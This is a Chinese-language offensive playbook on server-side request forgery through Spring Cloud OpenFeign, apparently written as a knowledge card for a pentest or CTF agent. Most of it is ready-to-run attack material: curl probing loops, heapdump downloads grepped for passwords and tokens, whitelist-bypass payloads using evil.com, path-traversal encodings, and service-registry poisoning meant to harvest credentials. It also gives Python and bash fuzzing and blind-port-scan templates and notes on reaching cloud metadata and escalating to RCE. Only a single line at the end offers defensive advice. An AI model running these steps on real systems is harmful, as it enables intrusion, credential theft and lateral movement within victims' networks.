---
title: Feign SSRF：@FeignClient 占位符注入、路径拼接与内网穿透
categories: ["web"]
topics: ["Feign SSRF", "Spring Cloud OpenFeign", "URL 占位符注入", "重定向跟随"]
signals: ["@FeignClient", "FeignException", "lb://", "feign.Client", "url = \"${"]
load_when: 目标使用 Spring Cloud OpenFeign，且存在代理/回调/图片抓取类接口或响应中泄漏 Feign 异常栈时加载
---

# Feign SSRF：@FeignClient 占位符注入、路径拼接与内网穿透

> **适用版本**：Spring Cloud OpenFeign 3.x–4.x（Spring Cloud 2020.0–2023.0.x）、OpenFeign 10.x–13.x；Spring Boot 2.4–3.3。`spring.cloud.openfeign.*` 前缀在 2022.0 起替代旧的 `feign.*`，旧前缀在新版本仍部分兼容，需核实。
> **最后更新**：2026-12-06
> **覆盖**：`@FeignClient` 的 URL 决策顺序、`${}` 占位符与 `@PathVariable` 模板注入、重定向跟随、header 透传、与 Spring Cloud LoadBalancer/注册中心的组合、无法使用 gopher 时的降级目标与探测手法。
> **参考**：见文末「参考来源」。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：响应或日志里出现 `feign.FeignException`、`feign.RetryableException`、`SynchronousMethodHandler`、`LoadBalancerFeignClient`；第二信号：业务接口语义就是"帮我请求某个 URL"（图片转存、Webhook 回调、URL 预览、健康检查）。

```bash
T=10.0.0.5
# 1) 依赖与版本线索（错误页、静态资源里的 banner、build-info）
curl -s http://$T/actuator/info | head -c 500; echo
curl -s http://$T/actuator/env | jq -r '.propertySources[].properties|keys[]?' \
  | grep -Ei 'feign|loadbalancer|eureka|nacos|consul' | sort -u
# 2) 是否存在 Feign 客户端 Bean（beans 端点常被裁掉，但值得一试）
curl -s http://$T/actuator/beans | jq -r '..|objects|select(.type?|test("Feign";"i"))|.bean' 2>/dev/null | head
# 3) 行为判定：同一入口三种输入，比较状态码/长度/耗时/报错体
for u in "http://127.0.0.1:8080/" "http://10.0.0.1:1/" "http://example.com/"; do
  curl -s -o /tmp/o -w "$u -> %{http_code} %{size_download} %{time_total}\n" \
    --max-time 8 "http://$T/api/proxy?url=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1]))' "$u")"
  head -c 200 /tmp/o; echo
done
# 4) 带外确认（DNS 侧）
curl -s "http://$T/api/proxy?url=http://$(date +%s).oast.example/"
```

| 现象 | 推断 |
|---|---|
| 报错含 `feign.RetryableException: connect timed out` | Feign 直连目标，端口不通；可作为盲 SSRF 的布尔信号 |
| 报错含 `LoadBalancerFeignClient` / `No instances available` | 走了服务发现，服务名可控时优先打注册中心 |
| 响应原样返回内网页面 | 有回显 SSRF，直接读 actuator |
| 200 但 body 为空、耗时可测差异 | 盲 SSRF，用时间/状态码做 oracle |
| `/actuator/env` 含 `spring.cloud.openfeign.client.config` | 客户端级配置存在，可关注 `url`/超时/重定向开关 |
| 业务侧参数名形如 `url`/`target`/`host`/`endpoint` | 高概率就是 SSRF 入口 |

## 核心知识点

### 1. Feign 的 URL 决策顺序

- `FeignClientFactoryBean` 生成代理时先看注解上的 `url` 属性：非空则 `resolve(url)` 展开 `${...}` 占位符，得到硬编码目标；为空则把 `name` 当作服务 id，交给 `Client` 的负载均衡实现（Spring Cloud 2020+ 是 `FeignBlockingLoadBalancerClient`，更早是 `LoadBalancerFeignClient`）。
- 因此两个面都可控：`url="${...}"` 的**占位符面**（值来自 Environment）和 `name="..."` 的**服务发现面**（值来自注册中心）。
- `name` 里直接写 `http://host:port` 时，部分版本会把它当绝对 URL 而不做服务发现（因为它已经像 URL）；这一行为随版本变化，需实测。【需实测】
- 方法级映射同样参与：`@GetMapping("{url}")`/`@RequestLine("GET {url}")` 的模板在 `RequestTemplate.resolve()` 阶段做**纯字符串替换**，不会校验结果是否为内网地址；替换后若含 `http://`，最终请求就打到那个地址。

### 2. 占位符注入的三种入口

- 应用自身把用户输入写进 `Environment`：常见于 `@ConfigurationProperties` 绑定请求体、`System.setProperty`、"多租户配置"这类实现；只要键名命中 `${...}`，后续 Feign 请求就改道。
- `/actuator/env` 可写 + 目标 bean 为 `@RefreshScope`（或重启）：写入 `user.service.url=http://10.0.0.9:8080` 后触发 `/actuator/refresh`，占位符重新解析。普通 Feign 代理 bean 不会因 refresh 重建，需实测是否真的生效。【需实测】
- 启动参数面：`SPRING_APPLICATION_JSON`、`--xxx.url=`、`spring.config.import` 指向可控地址，都能在不碰代码的情况下改占位符值。
- 判断技巧：把候选键名在 `/actuator/env` 里 grep 一遍，命中即说明占位符真的来自环境（例如 `spring.cloud.openfeign.client.config.default.url`）。

### 3. 路径拼接与同主机越权

- `@FeignClient(path="/api")` + 方法参数进来的相对路径会拼成 `http://internal/api/<用户输入>`；输入 `../actuator/env` 时，Feign 不做点段归一化（`java.net.URI` 不调用 `normalize()` 就保留 `..`），请求原样发出。
- 服务端（Tomcat/Jetty）在路由前会归一化 `/api/../actuator/env` → `/actuator/env`，于是**只校验 host 的白名单形同虚设**，可以打到同主机上任意受保护路径。
- 反向同理：`/api/..%2f..%2fmanager/html` 在部分容器上可越权访问管理面；`;` 矩阵参数（`/api/..;/actuator`）对某些版本的路由器也有效。
- 该技巧的验证方式很直接：对比 `?url=/api/../actuator/env` 与 `?url=/api/actuator/env` 的响应差异。

### 4. 重定向跟随

- JDK 默认客户端 `feign.Client.Default` 基于 `HttpURLConnection`，对 GET/HEAD 默认跟随 3xx；POST 不跟随（`HttpURLConnection` 语义）。
- Apache HttpClient / OkHttp 客户端的默认重定向策略不同：Apache 的 `DefaultRedirectStrategy` 只对 GET/HEAD 跟随，OkHttp 默认跟随；是否被 Spring Cloud 显式关闭随版本变化，需实测。
- 利用价值：白名单只校验首跳域名时，先请求 `http://allowed.example/302`，被重定向到 `http://169.254.169.254/latest/meta-data/`，绕开 URL 校验；同法可绕"只允许 https"（首跳 https 合法，二跳 http 内网）。
- 反向风险：目标内部有开放重定向（登录跳转、`next=` 参数）时，即使 Feign 不跟随，也可以把它当"跳板"配合其他组件。

### 5. Header 透传与内部鉴权绕过

- `@RequestHeader Map<String,String>`、`@RequestHeader HttpHeaders` 会把调用方送来的头整体带到下游；实际项目里更常见的是 `RequestInterceptor` 直接复制 `RequestContextHolder` 的请求头（含 `Authorization`、`Cookie`、`X-Forwarded-*`）。
- 打内网管理面时，`X-Forwarded-For: 127.0.0.1`、`X-Real-IP: 127.0.0.1`、`X-Originating-IP` 能绕过只做 IP 白名单的中间件；部分网关还信任 `X-Forwarded-Prefix`/`X-Rewrite-URL`。
- `Host` 头被 `@RequestHeader("Host")` 显式设置时可影响下游虚拟主机路由；`HttpURLConnection` 对 `Host` 的处理受限，需实测是否真的生效。【需实测】
- 横向价值：内网 Consul/Nacos/Eureka 的 ACL 常按来源 IP 放行，从应用进程发起即天然"内网可信源"。

### 6. 与 Spring Cloud LoadBalancer 的组合

- `@FeignClient(name="user-service")`（无 `url`）时，请求流程是 `FeignBlockingLoadBalancerClient.execute()` → `LoadBalancerClient.choose(serviceId)` → `ServiceInstance.getUri()` → 用实例的 host/port 重写 URI，path 与 header 原样保留。
- 攻击面由此从"URL 参数"扩展到"注册中心"：Eureka 的 `POST /eureka/apps/{app}` 无认证即可注册实例；Nacos 默认 `nacos/nacos`；Consul 8500 无 ACL 时可注册服务。注册一个 `host=10.0.0.9, port=80` 的实例，就能让目标集群把带凭证的请求打到攻击者机器，或把 `host` 写成内网任意地址形成 SSRF。
- 即使不能写注册中心，只要 `name` 来自用户输入且未被白名单限制，也可借 `lb://` 语义把请求导向已注册的任意服务——这属于"横向访问"，比直接 SSRF 更隐蔽。
- 端口/协议注意：`ServiceInstance` 的 `secure` 字段决定 `https`，多数实现默认 `http`；打内网 TLS 管理面时需要显式配置。

### 7. gopher 不可用时的降级

- Feign 的抽象只有 `feign.Client#execute(Request, Options) -> Response`，本质是 HTTP 客户端，**发不出 gopher/原始 TCP**，Redis、MySQL、Memcached、SMTP 这类非 HTTP 协议打不了（除非目标提供 HTTP 封装）。
- 可降级的目标：actuator（`/env`、`/heapdump`、`/logfile`、`/mappings`）、Consul 8500、Eureka 8761、etcd 2379（HTTP JSON）、Docker API 2375、kubelet 10250/10255、K8s API 8080/6443、Jenkins、MinIO 9000、Elasticsearch 9200、RabbitMQ 15672、YARN 8088、Jupyter 8888。
- 读文件类降级：`/actuator/env`（配置与口令）、`/actuator/heapdump`（堆转储，离线提取内存中的密钥/JWT/DB 口令）、`/actuator/logfile`（若开启）、`/actuator/threaddump`。
- 探测类降级：时间差（`connect timed out` vs 立即 500）、错误文本差异（`Connection refused`/`Unknown host`）、响应长度差异；有回显时用 `/actuator/health` 的 JSON 结构做指纹。
- 若确实需要非 HTTP 协议：找一个能发任意协议的中间件（内网代理、Fastjson/Jolokia、Spring Cloud Gateway 的 `uri: gopher://` 不成立，但 `spring.cloud.gateway.routes` 可指向 `http://` 内部服务再二次利用），或先拿到命令执行。

## 攻击链与解题流程

### Step 1 定位可控入口

**目的**：找出"用户输入最终进了 Feign 模板"的位置。
**命令**：

```bash
# 常见参数名扫一遍，看谁改变了出站行为
for k in url uri target host endpoint callback webhook imageUrl next; do
  code=$(curl -s -o /dev/null -w '%{http_code}' --max-time 6 \
    "http://$T/api/proxy?$k=http://127.0.0.1:1/")
  echo "$k $code"
done
```

**前提**：已知或可枚举业务接口；接口语义涉及"代为请求"。
**失败分支**：参数名不在列表 → 从 JS/前端路由、Swagger (`/v3/api-docs`、`/swagger-ui`) 反推；接口需要鉴权 → 先找未授权接口或默认口令。

### Step 2 建立可靠的 oracle

**目的**：确认请求确实从应用侧发出，并能区分"通/不通"。
**命令**：

```bash
# 攻击者机器上起一个最小 HTTP 服务，观察是否收到请求
python3 -m http.server 8000 --bind 0.0.0.0
# 目标侧触发
curl -s "http://$T/api/proxy?url=http://10.0.0.9:8000/ping"
# 对照组：不存在的内网端口
curl -s -o /dev/null -w '%{http_code} %{time_total}\n' \
  "http://$T/api/proxy?url=http://10.0.0.1:1/"
```

**前提**：目标可出网到攻击者地址；或至少能连通内网。
**失败分支**：无回连 → 目标被出网策略限制，改打内网目标（用时间差/错误文本判断）；完全无差异 → 加 `?x=` 参数绕过缓存、换 DNS 带外。

### Step 3 打内网 HTTP 面

**目的**：从 SSRF 升级为数据读取。
**命令**：

```bash
for p in /actuator/env /actuator/heapdump /actuator/mappings /v3/api-docs; do
  curl -s -o /tmp/r -w "$p %{http_code} %{size_download}\n" \
    "http://$T/api/proxy?url=http://127.0.0.1:8080$p"
done
curl -s "http://$T/api/proxy?url=http://127.0.0.1:8080/actuator/env" | jq '.propertySources[0]'
```

**前提**：内网目标端口开放且路径可读。
**失败分支**：只允许访问特定域名 → 用 `@`、`#`、十进制 IP、重定向绕过；内网目标需 Host 头 → 用 `@RequestHeader` 透传或让 Feign 客户端指向 IP + 手工 `Host`。

### Step 4 借路径拼接/重定向越权

**目的**：在"只校验 host"的白名单下打到同主机其他路径。
**命令**：

```bash
base="http://$T/api/proxy?url="
# 同主机路径穿越（服务端归一化）
curl -s "${base}http://127.0.0.1:8080/api/../actuator/env"
# 302 跳板：先落在攻击者可控的合法域名，再跳内网
curl -s "${base}http://allowed.example/r?to=http://127.0.0.1:8080/actuator/env"
# 编码变体
for p in '..%2f' '..%252f' '../../' '..;/'; do
  curl -s -o /dev/null -w "$p %{http_code}\n" "${base}http://127.0.0.1:8080/api/${p}actuator/env"
done
```

**前提**：白名单存在且只看 host；服务端会归一化点段。
**失败分支**：容器拒绝 `..`（400）→ 改用 `;`、双写 `....//`、`%2e%2e`；重定向被禁 → 直接打内网 IP，或找目标站内开放重定向。

### Step 5 升级：从 SSRF 到 RCE 或横向

**目的**：把"能读内网"变成"能控制内网"。
**命令**：

```bash
# 5.1 读堆转储拿凭据
curl -s -o heap.hprof "http://$T/api/proxy?url=http://127.0.0.1:8080/actuator/heapdump"
strings heap.hprof | grep -Ei 'password|secret|token' | head
# 5.2 若内网有未授权配置中心/broker，继续按 Cloud Bus 思路打
curl -s "http://$T/api/proxy?url=http://10.0.0.5:15672/api/overview"
```

**前提**：内网存在未授权管理面；或 SSRF 可写（内网有 `/actuator/env` 可 POST）。
**失败分支**：只能 GET → 找 `@PostMapping` 代理接口或用重定向把 GET 变 POST（不可行，需换目标）；无 heapdump → 读 `/actuator/env`、`/actuator/configprops` 逐步收集。

## 常见变体与绕过

- 白名单绕过清单：`http://127.0.0.1@evil.com`、`http://evil.com#@127.0.0.1`、`http://evil.com?.allowed.com`、`http://allowed.com.evil.com`、结尾点 `http://127.0.0.1./`、`http://LOCALHOST/`、`http://2130706433/`、`http://0x7f000001/`、`http://0177.0.0.1/`、`http://127.1/`、`http://[::ffff:127.0.0.1]/`、`http://[::1]/`、`//evil.com`（协议相对）、`http://evil.com%2f@127.0.0.1`。
- 编码/规范化：`%2e%2e%2f`、`..%2f`、`..%252f`（双解码）、`..%5c`（Windows 分隔符）、`....//`、`..;/`、全角/Unicode 点（多在修复后失效）。
- 大小写与 scheme 混淆：`HTTP://`、`HtTp://`、`file://`（Feign 不实现，直接报错）、`jar:`、`gopher://`（不可用，见上文）。
- DNS 重绑定：先让域名解析到白名单 IP 通过校验，再解析到 127.0.0.1；Feign 不做二次校验，命中率高但需要可控 DNS。
- 302 跳板：白名单只查首跳时最有效；配合目标站内任意开放重定向。
- `name` 注入：`@FeignClient(name="${svc}")` 时把 `svc` 写成 `http://evil`；或直接写 `lb://` 前缀诱导走 LB。
- 注册中心投毒：Eureka `POST /eureka/apps/APP`、Nacos `POST /nacos/v1/ns/instance`、Consul `PUT /v1/agent/service/register`，让 Feign 解析到攻击者地址。
- header 注入：`X-Forwarded-For`/`X-Real-IP`/`X-Forwarded-Host` 打内网 IP 白名单；`Authorization` 透传打内网 API。

## 工具与脚本模板

### 依赖与版本

| 工具/库 | 版本 | 用途 |
|---|---|---|
| curl | ≥7.86 | 手工探测、`--path-as-is` 控制点段 |
| python3 + requests | 2.31+ | 批量变体 fuzz、计时 oracle |
| ffuf | 2.1.x | 参数名/路径字典爆破 |
| Burp Suite | 2023+ | 变体编码与重放（Collaborator 判带外） |
| jq | ≥1.6 | 解析 actuator JSON |
| JDK 自带 `java.net.URI` | 任意 | 本地验证 Feign 是否归一化点段 |

模板一：编码变体批量探测（回显/时间双判据）

```python
#!/usr/bin/env python3
import sys, time, requests
BASE, PARAM = sys.argv[1], sys.argv[2]      # http://T/api/proxy , url
HOST = sys.argv[3] if len(sys.argv) > 3 else "http://127.0.0.1:8080"
PAYLOADS = [
    "/actuator/env", "/api/../actuator/env", "/api/..%2factuator/env",
    "/api/%2e%2e/actuator/env", "/api/..%252f..%252factuator/env",
    "/api/..;/actuator/env", "/api/....//actuator/env",
]
for p in PAYLOADS:
    t0 = time.time()
    try:
        r = requests.get(BASE, params={PARAM: HOST + p}, timeout=10, verify=False)
        body = r.text[:80].replace("\n", " ")
        print(f"{r.status_code:3d} {r.elapsed.total_seconds():5.2f}s {p:40s} {body}")
    except Exception as e:
        print(f"ERR {time.time()-t0:5.2f}s {p:40s} {type(e).__name__}")
```

模板二：盲 SSRF 端口/路径探测（基于错误文本与耗时）

```bash
#!/usr/bin/env bash
# usage: ./blind.sh http://T/api/proxy url "10.0.0.5"
set -u
BASE=$1; PARAM=$2; HOST=$3
for port in 22 80 443 2375 2379 3306 5000 6379 8080 8500 8761 9200 15672; do
  t0=$(date +%s%N)
  out=$(curl -s -o /tmp/b -w '%{http_code}' --max-time 6 "$BASE?$PARAM=http://$HOST:$port/")
  t1=$(date +%s%N)
  ms=$(( (t1 - t0) / 1000000 ))
  printf '%-6s %-4s %5sms %s\n' "$port" "$out" "$ms" "$(head -c 60 /tmp/b | tr -d '\n')"
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 把 `name` 当普通字符串 | 以为是 SSRF，实际走了服务发现，报 `No instances available` | 看异常类名是 `LoadBalancerFeignClient` 还是 `Client$Default` |
| 忽略 `path` 前缀拼接 | 打 `/actuator/env` 一直 404 | 先确认 `@FeignClient(path=...)`；再试 `../` 与绝对路径覆盖 |
| 以为 Feign 会跟随所有重定向 | POST 打到 302 无反应 | 分别用 GET/POST 测，记录 `Location` 与最终状态码 |
| 直接写内网 IP 被 WAF 拦 | 403/400，无回连 | 用十进制/十六进制 IP、`@`、`[::]`、DNS 重绑定 |
| 用 `url=` 传 `file://`、`gopher://` | 立即抛 `UnknownHostException`/`ProtocolException` | Feign 只支持 http/https，改走内网 HTTP 面 |
| 忽略 header 透传 | 内网接口一直 401 | 加 `X-Forwarded-For: 127.0.0.1`，或检查 `RequestInterceptor` 是否复制了原始头 |
| 占位符改了没生效 | `/actuator/env` 值已变但请求目标未变 | Feign 代理非 `@RefreshScope`，普通刷新不重建；需重启或找实际重建点 |
| 误判 200 为成功 | 网关兜底页返回 200 | 比对 body 指纹与 `Content-Length`，用已知路径 `/actuator/health` 做基线 |

## 进阶方向

- 云元数据：AWS IMDSv2 需要先 `PUT /latest/api/token`（Feign 可发 PUT + `X-aws-ec2-metadata-token-ttl-seconds`），再带 token GET；GCP 需 `Metadata-Flavor: Google`，Azure 需 `Metadata: true`——都能用 `@RequestHeader` 满足。
- 与 actuator 写面组合：先 `POST /actuator/env` 改 `spring.cloud.config.uri` 或 `logging.config`，再 `/actuator/refresh`，把 SSRF 升级成 RCE（与 Cloud Bus 篇的链路互为补充）。
- 注册中心投毒后持久化：Eureka 实例 30s 心跳可维持，Nacos 临时实例默认 ephemeral，可长期把流量引到攻击者侧做凭证收割。
- 结合 heapdump：从堆里提取 `feign.Client` 配置、内网服务名、JWT 签名密钥，再回头打内网 API。
- 网关层同源问题：Spring Cloud Gateway 的 `uri` 动态路由若来自配置/请求，同样构成 SSRF，且不受 Feign 的 HTTP-only 限制。
- 防御视角：统一出口代理 + 目标白名单 + 禁止跟随重定向 + 关闭 `/actuator/env`，是这条链上最有效的三件事。

## 参考来源

1. Spring Cloud OpenFeign Reference — https://docs.spring.io/spring-cloud-openfeign/reference/（访问于 2026-12-06）
2. OpenFeign 源码仓库 — https://github.com/OpenFeign/feign（访问于 2026-12-06）
3. Spring Cloud LoadBalancer 文档 — https://docs.spring.io/spring-cloud-commons/reference/spring-cloud-commons/loadbalancer.html（访问于 2026-12-06）
4. Feign RequestTemplate Javadoc — https://javadoc.io/doc/io.github.openfeign/feign-core/latest/feign/RequestTemplate.html（访问于 2026-12-06）
5. OWASP SSRF Prevention Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html（访问于 2026-12-06）
6. PortSwigger SSRF — https://portswigger.net/web-security/ssrf（访问于 2026-12-06）
7. AWS EC2 Instance Metadata（IMDSv2）— https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/ec2-instance-metadata.html（访问于 2026-12-06）
8. Spring Boot Actuator Endpoints — https://docs.spring.io/spring-boot/reference/actuator/endpoints.html（访问于 2026-12-06）
